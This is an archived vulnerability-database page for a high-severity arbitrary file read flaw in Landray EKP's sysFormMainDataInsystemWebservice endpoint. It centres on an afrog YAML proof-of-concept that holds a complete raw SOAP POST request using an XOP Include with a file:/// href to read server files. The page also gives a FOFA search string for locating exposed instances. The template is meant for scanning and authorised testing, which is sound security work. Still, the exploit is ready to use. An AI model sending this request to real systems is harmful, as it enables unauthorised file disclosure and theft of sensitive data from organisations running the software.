---
title: 'landray-ekp-sysFormMainDataInsystemWebservice-fileread: Landray EKP sysFormMainDataInsystemWebservice File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-ekp-sysFormMainDataInsystemWebservice-fileread.yaml
biupoc_url: https://poc.biu.life/ti/APHN7cq4NtaE3sokI9KmFjXwQfux4q7gN4REjmlkkWxPBTE51rtuz3VrVxmEyxasK_R5Wu4vK4ElL_1tpO-NRcVbJl6Y9sSI_uikg_Oaae5FLjOTn7EWm-_G0M6VC38REA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sysFormMainDataInsystemWebservice%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://vuldb.com/?id.284674
- https://github.com/advisories/GHSA-fpgf-f3hj-fcgm
- https://nvd.nist.gov/vuln/detail/CVE-2024-11239
---

# landray-ekp-sysFormMainDataInsystemWebservice-fileread: Landray EKP sysFormMainDataInsystemWebservice File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/APHN7cq4NtaE3sokI9KmFjXwQfux4q7gN4REjmlkkWxPBTE51rtuz3VrVxmEyxasK_R5Wu4vK4ElL_1tpO-NRcVbJl6Y9sSI_uikg_Oaae5FLjOTn7EWm-_G0M6VC38REA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray EKP System sysFormMainDataInsystemWebservice interface has an arbitrary file read vulnerability.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-ekp-sysFormMainDataInsystemWebservice-fileread

info:
  name: Landray EKP sysFormMainDataInsystemWebservice File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray EKP System sysFormMainDataInsystemWebservice interface has an arbitrary file read vulnerability.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sysFormMainDataInsystemWebservice%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: landray,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
  hostname: request.url.host

rules:
  r0:
    request:
      raw: |-
        POST /sys/webservice/sysFormMainDataInsystemWebservice HTTP/1.1
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.3319.102 Safari/537.36
        Connection: close
        Content-Type: multipart/related; boundary=----{{rboundary}}
        SOAPAction: 
        Accept-Encoding: gzip, deflate

        ------{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.maindata.xform.sys.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getData>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getData>
        </soapenv:Body>
        </soapenv:Envelope>
        ------{{rboundary}}--
    expression: |
      response.status == 500 &&
      response.body.ibcontains(b'Unmarshalling Error:')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-ekp-sysformmaindatainsystemwebservice-fileread-landray-ekp-sysformmaindatainsystem.yaml`](../../pocs/2025/2025_landray-ekp-sysformmaindatainsystemwebservice-fileread-landray-ekp-sysformmaindatainsystem.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-ekp-sysFormMainDataInsystemWebservice-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sysFormMainDataInsystemWebservice%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://vuldb.com/?id.284674
- https://github.com/advisories/GHSA-fpgf-f3hj-fcgm
- https://nvd.nist.gov/vuln/detail/CVE-2024-11239
